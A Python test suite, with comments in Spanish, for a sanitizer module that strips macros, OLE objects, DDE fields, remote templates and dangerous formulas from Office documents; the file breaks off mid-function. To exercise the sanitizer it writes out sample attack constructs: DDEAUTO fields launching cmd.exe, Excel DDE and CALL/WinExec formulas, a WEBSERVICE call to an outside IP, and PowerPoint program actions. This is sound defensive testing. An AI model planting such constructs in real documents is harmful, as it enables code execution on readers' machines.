# Se lanza con: python tests/test_documentos.py (documentos inofensivos generados aquí, en memoria; no usa la red ni tu remany-datos ni necesita Office:
# las «macros» son bytes de relleno, porque remAny quita la parte entera sin leer lo que lleva)
import io
import sys
import warnings
import zipfile
from pathlib import Path

import pyzipper

from remany import documentos

R = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/"
M = "http://schemas.microsoft.com/office/2006/relationships/"
DOCX = "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"
DOCM = "application/vnd.ms-word.document.macroEnabled.main+xml"
VBA = "application/vnd.ms-office.vbaProject"
CABECERA = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
TEXTO = CABECERA.encode() + b'<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Hola</w:t></w:r></w:p></w:body></w:document>'
MACROS = b"\xd0\xcf\x11\xe0" + b"relleno que hace de proyecto VBA" * 40


def tipos(principal, *mas, parte="/word/document.xml"):
    return (CABECERA + f'<Types xmlns="{documentos.NS_TIPOS}"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            f'<Default Extension="xml" ContentType="application/xml"/><Default Extension="png" ContentType="image/png"/>'
            f'<Override PartName="{parte}" ContentType="{principal}"/>' + "".join(mas) + "</Types>").encode()


def rels(*relaciones):
    """relaciones: (Id, Type, Target) o (Id, Type, Target, "External")"""
    return (CABECERA + f'<Relationships xmlns="{documentos.NS_RELS}">' + "".join(
        f'<Relationship Id="{r[0]}" Type="{r[1]}" Target="{r[2]}"' + (f' TargetMode="{r[3]}"' if len(r) > 3 else "") + "/>" for r in relaciones) + "</Relationships>").encode()


def empaquetar(partes):
    """El zip de un documento a partir de [(nombre, bytes)] (lista: se pueden repetir nombres)."""
    memoria = io.BytesIO()
    with warnings.catch_warnings(), zipfile.ZipFile(memoria, "w", zipfile.ZIP_DEFLATED) as z:
        warnings.simplefilter("ignore")  # zipfile avisa de los nombres repetidos, que aquí son a propósito
        for nombre, datos in partes:
            z.writestr(nombre, datos)
    return memoria.getvalue()


def abrir(datos):
    with zipfile.ZipFile(io.BytesIO(datos)) as z:
        return {nombre: z.read(nombre) for nombre in z.namelist()}


RAIZ = ("_rels/.rels", rels(("rId1", R + "officeDocument", "word/document.xml")))
IMAGEN = ("word/media/image1.png", b"\x89PNG de mentira")
ENLACES = [("rId1", R + "image", "media/image1.png"), ("rId2", R + "hyperlink", "https://example.com/", "External")]
# El mismo documento sin macros y con ellas, como los escribe Word: la parte, su tipo, su relación desde el documento, y vbaData.xml colgando del proyecto
docx = empaquetar([("[Content_Types].xml", tipos(DOCX)), RAIZ, ("word/document.xml", TEXTO), ("word/_rels/document.xml.rels", rels(*ENLACES)), IMAGEN])
docm = empaquetar([
    ("[Content_Types].xml", tipos(DOCM, f'<Override PartName="/word/vbaProject.bin" ContentType="{VBA}"/>',
                                  '<Override PartName="/word/vbaData.xml" ContentType="application/vnd.ms-word.vbaData+xml"/>')),
    RAIZ, ("word/document.xml", TEXTO),
    ("word/_rels/document.xml.rels", rels(*ENLACES, ("rId3", M + "vbaProject", "vbaProject.bin"))),
    IMAGEN, ("word/vbaProject.bin", MACROS),
    ("word/_rels/vbaProject.bin.rels", rels(("rId1", M + "wordVbaData", "vbaData.xml"))),
    ("word/vbaData.xml", b"<wne:vbaSuppData xmlns:wne='http://schemas.microsoft.com/office/word/2006/wordml'/>"),
])

# 1. Lo que no es un documento de Office moderno no es asunto de este módulo: None
for nombre, datos in (("texto", b"esto no es nada"), ("ejecutable", Path(sys.executable).read_bytes()),
                      ("zip corriente", empaquetar([("a.txt", b"a")])),
                      ("otro paquete con la misma forma (.nupkg)", empaquetar([("[Content_Types].xml", tipos("application/xml")), ("_rels/.rels", rels(("r", "http://x/manifest", "a.nuspec")))]))):
    assert documentos.desarmar(datos, "x") is None, nombre
cifrado = io.BytesIO()
with pyzipper.AESZipFile(cifrado, "w", encryption=pyzipper.WZ_AES) as z:  # un zip con contraseña que lleva dentro los nombres de un documento: es un zip con contraseña
    z.setpassword(b"clave")
    for nombre, datos in abrir(docm).items():
        z.writestr(nombre, datos)
assert documentos.desarmar(cifrado.getvalue(), "x.docm") is None

# ...salvo el contenedor de antes (.doc, .xls, un documento con contraseña, un .msi): se reconoce por sus primeros bytes; uno roto no se toca y se dice
# (los de verdad, en el apartado 9)
antiguo = documentos.desarmar(bytes.fromhex("d0cf11e0a1b11ae1") + b"\0" * 504, "informe.doc")
assert antiguo[:2] == (None, "informe.doc") and "fichero compuesto de OLE que no se puede desarmar" in antiguo[2], antiguo

# 2. Un documento sin macros se queda como está, y lo dice
assert documentos.desarmar(docx, "carta.docx") == (None, "carta.docx", "documento de Office sin nada activo")

# 3. Con macros: sale el mismo documento sin ellas, con el tipo y el nombre de un .docx
limpio, nombre, motivo = documentos.desarmar(docm, "factura.docm")
pesan = len(MACROS) + len(abrir(docm)["word/vbaData.xml"])
assert nombre == "factura.docx" and motivo == f"macros VBA fuera (word/vbaData.xml, word/vbaProject.bin; {pesan} bytes)", (nombre, motivo)
dentro = abrir(limpio)
assert sorted(dentro) == sorted(abrir(docx)), sorted(dentro)  # ni el proyecto, ni su .rels, ni vbaData.xml; todo lo demás, sí
assert all(dentro[parte] == datos for parte, datos in abrir(docx).items() if parte not in ("[Content_Types].xml", "word/_rels/document.xml.rels")), "las partes que no son índices no se tocan"
assert b"vba" not in dentro["[Content_Types].xml"].lower() and b"macroEnabled" not in dentro["[Content_Types].xml"] and DOCX.encode() in dentro["[Content_Types].xml"]
# Ida y vuelta: quitarle las macros al .docm da un paquete que dice lo mismo que el .docx de partida (mismos tipos y mismas relaciones, enlace externo incluido)
a, b = documentos._paquete(limpio), documentos._paquete(docx)
assert (a["tipos"], a["rels"], a["claves"]) == (b["tipos"], b["rels"], b["claves"]), (a["tipos"], a["rels"])
# La misma entrada da siempre los mismos bytes, y sobre lo ya desarmado no queda nada que hacer
assert documentos.desarmar(docm, "factura.docm")[0] == limpio
assert documentos.desarmar(limpio, "factura.docx")[0] is None
# El nombre dentro de un zip conserva su carpeta; uno sin extensión la gana; los índices generados son XML que el propio lector vuelve a leer
assert documentos.desarmar(docm, "pedidos/2026/factura.DOCM")[1] == "pedidos/2026/factura.docx"
assert documentos.desarmar(docm, "factura")[1] == "factura.docx"


def variante(cambios, quitar=()):
    """El .docm con unas partes cambiadas o añadidas ({nombre: bytes}) y otras quitadas."""
    partes = [(n, cambios.pop(n, d)) for n, d in abrir(docm).items() if n not in quitar]
    return empaquetar(partes + list(cambios.items()))


def sin_rastro(datos, nombre="x.docm"):
    """Desarma y comprueba que en lo que sale no queda el proyecto VBA por ninguna de sus señas; devuelve las partes."""
    limpio, _, motivo = documentos.desarmar(datos, nombre)
    assert limpio is not None, motivo
    dentro = abrir(limpio)
    assert not any(MACROS in d for d in dentro.values()), "los bytes de las macros siguen dentro"
    assert b"vbaproject" not in b"".join(dentro[n] for n in dentro if n.lower().endswith((".rels", "].xml"))).lower(), "queda una mención en los índices"
    return dentro


# 4. Las macros se reconocen por cualquiera de sus tres señas, aunque las otras dos mientan
# a) con otro nombre y otra extensión: la delata el tipo de la relación
sin_rastro(variante({"word/media/logo.png": MACROS, "word/_rels/document.xml.rels": rels(*ENLACES, ("rId3", M + "vbaProject", "media/logo.png"))},
                    quitar=("word/vbaProject.bin", "word/_rels/vbaProject.bin.rels", "word/vbaData.xml")))
# b) sin relación de macros y con el tipo puesto por extensión (Default): la delatan el tipo de contenido y el nombre; el Default también se va
dentro = sin_rastro(variante({"[Content_Types].xml": tipos(DOCM, f'<Default Extension="bin" ContentType="{VBA}"/>'),
                              "word/_rels/document.xml.rels": rels(*ENLACES, ("rId3", R + "image", "vbaProject.bin"))}))
assert b'Extension="bin"' not in dentro["[Content_Types].xml"]
# b2) solo el tipo de contenido: otro nombre, otra extensión y una relación que dice «imagen»
sin_rastro(variante({"[Content_Types].xml": tipos(DOCM, f'<Override PartName="/word/datos.dat" ContentType="{VBA}"/>'), "word/datos.dat": MACROS,
                     "word/_rels/document.xml.rels": rels(*ENLACES, ("rId3", R + "image", "datos.dat"))},
                    quitar=("word/vbaProject.bin", "word/_rels/vbaProject.bin.rels", "word/vbaData.xml")))
# b3) solo el nombre: tipo de contenido genérico y una relación que dice «imagen»
dentro = sin_rastro(variante({"[Content_Types].xml": tipos(DOCM, '<Default Extension="bin" ContentType="application/octet-stream"/>'),
                              "word/_rels/document.xml.rels": rels(*ENLACES, ("rId3", R + "image", "vbaProject.bin"))},
                             quitar=("word/_rels/vbaProject.bin.rels", "word/vbaData.xml")))
assert b'Extension="bin"' in dentro["[Content_Types].xml"] and "word/vbaProject.bin" not in dentro
# c) mayúsculas distintas en el zip y en la relación, destino absoluto y destino con %: los nombres de las partes no distinguen mayúsculas
for destino in ("VBAPROJECT.BIN", "/word/vbaProject.bin", "vbaProject%2Ebin", "../word/./vbaProject.bin"):
    sin_rastro(variante({"word/_rels/document.xml.rels": rels(*ENLACES, ("rId3", M + "vbaProject", destino))}))
mayusculas = empaquetar([(n.upper() if n.endswith(".bin") else n, d) for n, d in abrir(docm).items()])
sin_rastro(mayusculas)
# d) el esquema estricto y el de siempre terminan igual: cuenta el último tramo del tipo de la relación
sin_rastro(variante({"word/_rels/document.xml.rels": rels(*ENLACES, ("rId3", "http://purl.oclc.org/ooxml/officeDocument/relationships/vbaProject", "vbaProject.bin"))}))

# 5. Excel y PowerPoint: cada uno pasa a su tipo y su extensión sin macros; el binario de Excel (.xlsb) no cambia de nombre; un complemento no se desarma
for principal, parte, antes, despues in (
        ("application/vnd.ms-excel.sheet.macroEnabled.main+xml", "xl/workbook.xml", "libro.xlsm", "libro.xlsx"),
        ("application/vnd.ms-excel.template.macroEnabled.main+xml", "xl/workbook.xml", "plantilla.xltm", "plantilla.xltx"),
        ("application/vnd.ms-powerpoint.presentation.macroEnabled.main+xml", "ppt/presentation.xml", "charla.pptm", "charla.pptx"),
        ("application/vnd.ms-powerpoint.slideshow.macroEnabled.main+xml", "ppt/presentation.xml", "charla.ppsm", "charla.ppsx"),
        ("application/vnd.ms-word.template.macroEnabledTemplate.main+xml", "word/document.xml", "normal.dotm", "normal.dotx"),
        ("application/vnd.ms-excel.sheet.binary.macroEnabled.main", "xl/workbook.bin", "libro.xlsb", "libro.xlsb")):
    carpeta = parte.split("/")[0]
    otro = empaquetar([("[Content_Types].xml", tipos(principal, f'<Override PartName="/{carpeta}/vbaProject.bin" ContentType="{VBA}"/>', parte="/" + parte)),
                       ("_rels/.rels", rels(("rId1", R + "officeDocument", parte))), (parte, b"<x/>"),
                       (f"{carpeta}/_rels/{parte.split('/')[1]}.rels", rels(("rId1", M + "vbaProject", "vbaProject.bin"))), (f"{carpeta}/vbaProject.bin", MACROS)])
    limpio, nombre, motivo = documentos.desarmar(otro, antes)
    assert limpio is not None and nombre == despues, (antes, nombre, motivo)
    assert ("macroEnabled" in abrir(limpio)["[Content_Types].xml"].decode()) == antes.endswith(".xlsb"), antes
complemento = variante({"[Content_Types].xml": tipos("application/vnd.ms-excel.addin.macroEnabled.main+xml", f'<Override PartName="/word/vbaProject.bin" ContentType="{VBA}"/>')})
limpio, nombre, motivo = documentos.desarmar(complemento, "funciones.xlam")
assert limpio is None and nombre == "funciones.xlam" and "no se puede desarmar" in motivo and "complemento" in motivo, motivo

# 6. Ante un paquete raro no se toca nada y se dice por qué (nunca «sin macros»)
repetido = empaquetar(list(abrir(docm).items()) + [("word/_rels/document.xml.rels", rels(*ENLACES))])  # dos índices con el mismo nombre: cada lector vería uno
mismo_nombre = empaquetar(list(abrir(docm).items()) + [("WORD/vbaproject.BIN", b"otro")])
con_dtd = variante({"word/_rels/document.xml.rels": b'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY a "aaaa">]>' + rels(*ENLACES).split(b"\n", 1)[1]})
roto = variante({"word/_rels/document.xml.rels": b"<Relationships"})
utf16_con_dtd = variante({"word/_rels/document.xml.rels": ('<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE r [<!ENTITY a "aaaa">]><r/>').encode("utf-16")})
for nombre, datos, dice in (("nombres repetidos", repetido, "repetido"), ("repetido con otras mayúsculas", mismo_nombre, "repetido"), ("DTD", con_dtd, "DTD"),
                            ("DTD en UTF-16", utf16_con_dtd, "DTD"), ("XML roto", roto, "XML"), ("datos delante del zip", b"MZ" + b"\0" * 64 + docm, "delante"),
                            ("zip cortado", docm[:-40], "roto")):
    resultado = documentos.desarmar(datos, "x.docm")
    assert resultado is not None and resultado[0] is None and resultado[1] == "x.docm" and "no se puede desarmar" in resultado[2] and dice in resultado[2], (nombre, resultado)
tope = documentos.TOPE_PARTES
documentos.TOPE_PARTES = 5  # el .docm tiene 8 partes
try:
    assert "demasiado grande" in documentos.desarmar(docm, "x.docm")[2]
finally:
    documentos.TOPE_PARTES = tope

# 7. Con las macros, los objetos OLE se vacían (un contenedor OLE vacío), la plantilla remota se quita (su relación y su elemento en settings.xml) y lo demás
# (ActiveX, marcos de fuera) no se quita todavía, pero se cuenta. Un enlace que pulsa el usuario no cuenta
OLE = "application/vnd.openxmlformats-officedocument.oleObject"
activo = {
    "word/embeddings/oleObject1.bin": b"OLE",
    "word/activeX/activeX1.xml": b'<ax:ocx xmlns:ax="http://schemas.microsoft.com/office/2006/activeX" ax:classid="{8856F961-340A-11D0-A96B-00C04FD705A2}"/>',
    "word/settings.xml": b"<w:settings xmlns:w='http://schemas.openxmlformats.org/wordprocessingml/2006/main' xmlns:r='x'><w:attachedTemplate r:id='rId1'/></w:settings>",
    "word/_rels/settings.xml.rels": rels(("rId1", R + "attachedTemplate", "http://203.0.113.9/plantilla.dotm", "External")),
    "word/_rels/document.xml.rels": rels(*ENLACES, ("rId3", M + "vbaProject", "vbaProject.bin"), ("rId4", R + "oleObject", "embeddings/oleObject1.bin"),
                                         ("rId5", R + "control", "activeX/activeX1.xml"), ("rId6", R + "settings", "settings.xml"),
                                         ("rId7", R + "frame", "\\\\203.0.113.9\\recurso\\marco.htm", "External")),
}
limpio, _, motivo = documentos.desarmar(variante(dict(activo)), "x.docm")
assert limpio is not None, motivo
for dicho in ("objetos OLE vaciados (word/embeddings/oleobject1.bin)", "plantilla remota quitada (http://203.0.113.9/plantilla.dotm)",
              "controles ActiveX desactivados (word/activex/activex1.xml)", "contenido de fuera desviado a una ruta local que no existe (\\\\203.0.113.9\\recurso\\marco.htm)",
              ):
    assert dicho in motivo, (dicho, motivo)
assert "queda contenido activo" not in motivo, motivo  # todo lo de este documento se sabe neutralizar
assert "example.com" not in motivo and "macros de Excel" not in motivo and "objetos OLE incrustados (" not in motivo, motivo
dentro = abrir(limpio)
assert dentro["word/embeddings/oleObject1.bin"] == documentos.OLE_VACIO and b"oleObject" in dentro["word/_rels/document.xml.rels"], "el objeto se queda, vacío y con su relación"
assert b"attachedTemplate" not in dentro["word/_rels/settings.xml.rels"] and b"attachedTemplate" not in dentro["word/settings.xml"], "la plantilla remota, fuera del todo"
assert b"activeX1.xml" in dentro["word/_rels/document.xml.rels"] and b"{00000000-0000-0000-0000-000000000000}" in dentro["word/activeX/activeX1.xml"], "el control se queda, sin clase"
assert b'Target="remany-quitado"' in dentro["word/_rels/document.xml.rels"] and b"203.0.113.9" not in dentro["word/_rels/document.xml.rels"], "lo de fuera, desviado"
assert documentos.desarmar(limpio, "x.docx")[0] is None, "lo neutralizado ya no se vuelve a tocar"
# Un ActiveX sin classid no se puede desactivar así: se queda y se cuenta
sin_clase = variante({**activo, "word/activeX/activeX1.xml": b"<x/>"})
assert "queda contenido activo que remAny aún no quita: controles ActiveX (word/activex/activex1.xml)" in documentos.desarmar(sin_clase, "x.docm")[2]
# Sin macros: el objeto OLE también se vacía (el exploit del editor de ecuaciones, CVE-2017-11882, va así) y el documento no cambia de nombre
sin_macros_con_ole = empaquetar([("[Content_Types].xml", tipos(DOCX, f'<Default Extension="bin" ContentType="{OLE}"/>')), RAIZ, ("word/document.xml", TEXTO), ("word/embeddings/a.bin", b"OLE")])
vaciado, nombre_ole, motivo_ole = documentos.desarmar(sin_macros_con_ole, "x.docx")
assert nombre_ole == "x.docx" and abrir(vaciado)["word/embeddings/a.bin"] == documentos.OLE_VACIO and motivo_ole == "objetos OLE vaciados (word/embeddings/a.bin)", motivo_ole
# Un documento importado al abrir (altChunk): un RTF (así llevan el exploit 9 de 15 .docx reales) pasa a ser un RTF vacío; uno de un tipo que no se sabe
# vaciar se queda y se cuenta
importado = empaquetar([("[Content_Types].xml", tipos(DOCX, '<Default Extension="rtf" ContentType="application/rtf"/>')), RAIZ, ("word/document.xml", TEXTO),
                        ("word/_rels/document.xml.rels", rels(("rId9", R + "aFChunk", "ake.rtf"))), ("word/ake.rtf", b"{\\rtf1 aqui iria el exploit}")])
vaciado, _, motivo_chunk = documentos.desarmar(importado, "carta.docx")
assert abrir(vaciado)["word/ake.rtf"] == b"{\\rtf1}" and b"aFChunk" in abrir(vaciado)["word/_rels/document.xml.rels"], motivo_chunk
assert motivo_chunk == "documentos importados al abrir vaciados (word/ake.rtf)", motivo_chunk
raro = empaquetar([("[Content_Types].xml", tipos(DOCX)), RAIZ, ("word/document.xml", TEXTO), ("word/_rels/document.xml.rels", rels(("rId9", R + "aFChunk", "trozo.docx"))),
                   ("word/trozo.docx", b"PK otro documento")])
assert documentos.desarmar(raro, "x.docx") == (None, "x.docx", "documento de Office sin macros; queda contenido activo que remAny aún no quita: documentos importados al abrir (altChunk) (word/trozo.docx)")
# Sin macros, una plantilla remota sola también se quita
plantilla = empaquetar([("[Content_Types].xml", tipos(DOCX)), RAIZ, ("word/document.xml", TEXTO),
                        ("word/_rels/document.xml.rels", rels(("rId6", R + "settings", "settings.xml"))), ("word/settings.xml", activo["word/settings.xml"]),
                        ("word/_rels/settings.xml.rels", activo["word/_rels/settings.xml.rels"])])
sin_plantilla, _, motivo_plantilla = documentos.desarmar(plantilla, "x.docx")
assert b"attachedTemplate" not in abrir(sin_plantilla)["word/settings.xml"] + abrir(sin_plantilla)["word/_rels/settings.xml.rels"], motivo_plantilla
assert motivo_plantilla.startswith("plantilla remota quitada (http://203.0.113.9/plantilla.dotm)"), motivo_plantilla
hoja_macros = empaquetar([("[Content_Types].xml", tipos("application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml", parte="/xl/workbook.xml")),
                          ("_rels/.rels", rels(("rId1", R + "officeDocument", "xl/workbook.xml"))), ("xl/workbook.xml", b"<x/>"),
                          ("xl/_rels/workbook.xml.rels", rels(("rId1", M + "xlMacrosheet", "macrosheets/sheet1.xml"))),
                          ("xl/macrosheets/sheet1.xml", b'<xm:macrosheet xmlns="m" xmlns:xm="x"><sheetData><row r="1"><c r="A1"><f>EXEC("calc.exe")</f></c></row>'
                                                        b'<row r="2"><c r="A2"><f>HALT()</f></c></row></sheetData></xm:macrosheet>')])
sin_xlm, _, motivo_xlm = documentos.desarmar(hoja_macros, "x.xlsx")
assert abrir(sin_xlm)["xl/macrosheets/sheet1.xml"] == b'<xm:macrosheet xmlns="m" xmlns:xm="x"><sheetData/></xm:macrosheet>', motivo_xlm
assert motivo_xlm == "macros de Excel 4.0 vaciadas (xl/macrosheets/sheet1.xml)", motivo_xlm
assert documentos.desarmar(sin_xlm, "x.xlsx") == (None, "x.xlsx", "documento de Office sin nada activo"), "vaciada, ya no se cuenta"
# ...en un .xlsb la hoja de macros es binaria: se queda y se cuenta
hoja_bin = empaquetar([("[Content_Types].xml", tipos("application/vnd.ms-excel.sheet.binary.macroEnabled.main", parte="/xl/workbook.bin")),
                       ("_rels/.rels", rels(("rId1", R + "officeDocument", "xl/workbook.bin"))), ("xl/workbook.bin", b"libro"),
                       ("xl/_rels/workbook.bin.rels", rels(("rId1", M + "xlMacrosheet", "macrosheets/sheet1.bin"))), ("xl/macrosheets/sheet1.bin", b"EXEC")])
assert "queda contenido activo que remAny aún no quita: macros de Excel 4.0 (xl/macrosheets/sheet1.bin)" in documentos.desarmar(hoja_bin, "x.xlsb")[2]

# 7b. Campos DDE de Word (también partidos en varios trozos, en un campo simple y escondidos con un campo anidado): su instrucción pasa a QUOTE "" y lo que
# enseñaban se queda; los demás campos no se tocan
W = b'<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p>'
B, S, E = (f'<w:r><w:fldChar w:fldCharType="{t}"/></w:r>'.encode() for t in ("begin", "separate", "end"))
def instr(texto):
    return b'<w:r><w:instrText xml:space="preserve">' + texto + b"</w:instrText></w:r>"
cuerpo = (B + instr(b" DD") + instr(b'EAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc" ') + S + b"<w:r><w:t>Factura</w:t></w:r>" + E
          + B + instr(b" PAGE ") + S + b"<w:r><w:t>1</w:t></w:r>" + E
          + B + B + instr(b" QUOTE 68 68 69 ") + E + instr(b' c:\\\\x.exe ') + S + E
          + b'<w:fldSimple w:instr=" dde cmd &quot;/c calc&quot; "><w:r><w:t>x</w:t></w:r></w:fldSimple>' + b"</w:p></w:body></w:document>")
con_dde = empaquetar([("[Content_Types].xml", tipos(DOCX)), RAIZ, ("word/document.xml", cuerpo)])
sin_dde, _, motivo_dde = documentos.desarmar(con_dde, "x.docx")
texto_dde = abrir(sin_dde)["word/document.xml"]
assert motivo_dde == "campos DDE desactivados (word/document.xml)", motivo_dde
assert b"DD" not in texto_dde.replace(b"QUOTE 68 68 69", b"") and b"cmd" not in texto_dde and b"x.exe" not in texto_dde, texto_dde
assert texto_dde.count(b'QUOTE ""') == 3 and b" PAGE " in texto_dde and b"<w:t>Factura</w:t>" in texto_dde and b"QUOTE 68 68 69" in texto_dde, texto_dde
assert documentos.desarmar(sin_dde, "x.docx")[0] is None, "desactivados, ya no se vuelven a tocar"
# Fórmulas DDE de Excel y vínculos DDE guardados: fuera la fórmula (se queda el valor) y el servicio desviado; una fórmula normal con «|» en una cadena se queda
XLSX = "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"
hoja = (b'<worksheet xmlns="m"><sheetData><row r="1"><c r="A1"><f>cmd|\' /C calc\'!A0</f><v>0</v></c>'
        b'<c r="B1"><f>CONCAT("a|b",C1)</f><v>a|b</v></c></row></sheetData></worksheet>')
libro_dde = empaquetar([("[Content_Types].xml", tipos(XLSX, parte="/xl/workbook.xml")), ("_rels/.rels", rels(("rId1", R + "officeDocument", "xl/workbook.xml"))),
                        ("xl/workbook.xml", b"<x/>"), ("xl/worksheets/sheet1.xml", hoja),
                        ("xl/externalLinks/externalLink1.xml", b'<externalLink xmlns="m"><ddeLink ddeService="cmd" ddeTopic="/c calc"/></externalLink>')])
sin_dde_x, _, motivo_dde_x = documentos.desarmar(libro_dde, "x.xlsx")
dentro_x = abrir(sin_dde_x)
assert b"cmd|" not in dentro_x["xl/worksheets/sheet1.xml"] and b"<v>0</v>" in dentro_x["xl/worksheets/sheet1.xml"] and b'CONCAT("a|b",C1)' in dentro_x["xl/worksheets/sheet1.xml"]
assert b'ddeService="remany-quitado"' in dentro_x["xl/externalLinks/externalLink1.xml"], dentro_x
assert motivo_dde_x.startswith("campos DDE desactivados (xl/externallinks/externallink1.xml, xl/worksheets/sheet1.xml)"), motivo_dde_x
assert documentos.desarmar(sin_dde_x, "x.xlsx")[0] is None
# 2026-11-23: fórmulas que, sin DDE, arrancan algo o van a la red al calcularse (RTD, WEBSERVICE, IMAGE, CALL, REGISTER; también con «_xlfn.» y en minúsculas):
# fuera la fórmula y se queda el valor, en la misma hoja que una DDE; una función normal que acaba igual (MICALL) o el nombre en una cadena se quedan
activas = (b'<worksheet xmlns="m"><sheetData><row r="1"><c r="A1"><f>RTD("malo.servidor",,"x")</f><v>1</v></c>'
           b'<c r="B1"><f>_xlfn.WEBSERVICE("http://203.0.113.9/?"&amp;A2)</f><v>ok</v></c><c r="C1"><f>call("kernel32","WinExec","JCJ","calc",0)</f><v>2</v></c>'
           b'<c r="D1"><f>REGISTER.ID("x.dll","y")</f><v>3</v></c><c r="E1"><f>_xlfn.IMAGE("http://203.0.113.9/p.png")</f><v>4</v></c>'
           b'<c r="F1"><f>MICALL(A1)</f><v>5</v></c><c r="G1"><f>CONCAT("RTD(",A1)</f><v>6</v></c><c r="H1"><f>cmd|\'/c calc\'!A0</f><v>7</v></c></row></sheetData></worksheet>')
libro_activo = empaquetar([("[Content_Types].xml", tipos(XLSX, parte="/xl/workbook.xml")), ("_rels/.rels", rels(("rId1", R + "officeDocument", "xl/workbook.xml"))),
                           ("xl/workbook.xml", b"<x/>"), ("xl/worksheets/sheet1.xml", activas)])
sin_activas, _, motivo_activas = documentos.desarmar(libro_activo, "x.xlsx")
hoja_sin = abrir(sin_activas)["xl/worksheets/sheet1.xml"]
for fuera in (b"RTD(\"malo", b"WEBSERVICE", b"call(", b"REGISTER", b"IMAGE", b"cmd|"):
    assert fuera not in hoja_sin, (fuera, hoja_sin)
assert all(f"<v>{n}</v>".encode() in hoja_sin for n in (1, "ok", 2, 3, 4, 5, 6, 7)) and b"<f>MICALL(A1)</f>" in hoja_sin and b'CONCAT("RTD(",A1)' in hoja_sin, hoja_sin
assert motivo_activas == ("campos DDE desactivados (xl/worksheets/sheet1.xml); fórmulas que arrancan un programa o van a la red quitadas, con su último valor "
                          "(xl/worksheets/sheet1.xml)"), motivo_activas
assert documentos.desarmar(sin_activas, "x.xlsx") == (None, "x.xlsx", "documento de Office sin nada activo")
# 2026-11-23: una fórmula compartida mala (la primera celda la lleva escrita, las demás la usan con <f t="shared" si="N"/>) se va de todas sus celdas: las demás
# calculan lo mismo y, sin la primera, Excel daría el libro por dañado. Otra compartida inocente (si="1") se queda entera, y con la DDE pasa igual
compartidas = (b'<worksheet xmlns="m"><sheetData><row r="1"><c r="A1"><f t="shared" ref="A1:A3" si="0">RTD("x",,B1)</f><v>1</v></c>'
               b'<c r="B1"><f t="shared" ref="B1:B2" si="1">SUM(C1:C2)</f><v>9</v></c><c r="D1"><f t="shared" ref="D1:D2" si="2">cmd|\'/c calc\'!A0</f><v>0</v></c></row>'
               b'<row r="2"><c r="A2"><f t="shared" si="0"/><v>2</v></c><c r="B2"><f t="shared" si="1"/><v>8</v></c><c r="D2"><f si="2" t="shared"/><v>0</v></c></row>'
               b'<row r="3"><c r="A3"><f t="shared" si="0" /><v>3</v></c></row></sheetData></worksheet>')
hoja_compartida = documentos._sin_dde_excel(documentos._sin_formulas_activas(compartidas))
assert b'si="0"' not in hoja_compartida and b'si="2"' not in hoja_compartida and b"RTD(" not in hoja_compartida and b"cmd|" not in hoja_compartida, hoja_compartida
assert b'<f t="shared" ref="B1:B2" si="1">SUM(C1:C2)</f>' in hoja_compartida and b'<f t="shared" si="1"/>' in hoja_compartida, hoja_compartida
assert all(f"<v>{n}</v>".encode() in hoja_compartida for n in (1, 2, 3, 9, 8)), hoja_compartida
assert documentos._sin_formulas_activas(b"<x><f>SUM(A1)</f></x>") == b"<x><f>SUM(A1)</f></x>", "sin nada que quitar, igual"
# Acciones de PowerPoint que lanzan un programa: pasan a noaction y su destino se desvía; un enlace normal se queda
PPTX = "application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml"
diapositiva = (b'<p:sld xmlns:p="p" xmlns:a="a" xmlns:r="r"><a:hlinkClick r:id="rId1" action="ppaction://program"/>'
               b'<a:hlinkHover r:id="rId2" action="ppaction://hlinkfile"/></p:sld>')
presentacion = empaquetar([("[Content_Types].xml", tipos(PPTX, parte="/ppt/presentation.xml")), ("_rels/.rels", rels(("rId1", R + "officeDocument", "ppt/presentation.xml"))),
                           ("ppt/presentation.xml", b"<x/>"), ("ppt/slides/slide1.xml", diapositiva),
                           ("ppt/slides/_rels/slide1.xml.rels", rels(("rId1", R + "hyperlink", "file:///C:/Windows/System32/cmd.exe", "External"),
                                                                     ("rId2", R + "hyperlink", "https://example.com/", "External")))])
sin_accion, _, motivo_accion = documentos.desarmar(presentacion, "x.pptx")
dentro_p = abrir(sin_accion)
assert b'action="ppaction://noaction"' in dentro_p["ppt/slides/slide1.xml"] and b"ppaction://program" not in dentro_p["ppt/slides/slide1.xml"], dentro_p
assert b"cmd.exe" not in dentro_p["ppt/slides/_rels/slide1.xml.rels"] and b"https://example.com/" in dentro_p["ppt/slides/_rels/slide1.xml.rels"], dentro_p
assert motivo_accion == "acciones que lanzan un programa desactivadas (ppt/slides/slide1.xml)", motivo_accion
assert documentos.desarmar(sin_accion, "x.pptx")[0] is None

# 8. Una parte de macros se va aunque otra relación cualquiera le apunte, y esa relación se va con ella (no queda apuntando a nada);
# lo que cuelga del proyecto pero también usa el documento (una imagen) se queda
compartida = variante({"word/_rels/document.xml.rels": rels(*ENLACES, ("rId3", M + "vbaProject", "vbaProject.bin"), ("rId4", R + "customXml", "vbaData.xml"))})
dentro = sin_rastro(compartida)
assert "word/vbaData.xml" not in dentro and b"rId4" not in dentro["word/_rels/document.xml.rels"] and b"rId1" in dentro["word/_rels/document.xml.rels"]
comun = variante({"word/_rels/vbaProject.bin.rels": rels(("rId1", M + "wordVbaData", "vbaData.xml"), ("rId2", R + "image", "media/image1.png"))})
assert "word/media/image1.png" in sin_rastro(comun)
# ...y lo que solo cuelga del proyecto se va con él, sea lo que sea
solo_suya = variante({"word/_rels/vbaProject.bin.rels": rels(("rId1", R + "image", "media/oculta.png")), "word/media/oculta.png": b"solo la usan las macros"})
assert "word/media/oculta.png" not in sin_rastro(solo_suya)


# 9. Documentos antiguos (ficheros compuestos de OLE: .doc, .xls). Uno mínimo escrito aquí: el texto (WordDocument), y las macros en Macros/VBA, una pequeña
# (va en el miniflujo) y otra grande (en sectores normales), y un objeto incrustado en ObjectPool. Se vacían en su sitio y el texto no se toca
import struct


def compuesto(raiz_hijos, almacenes):
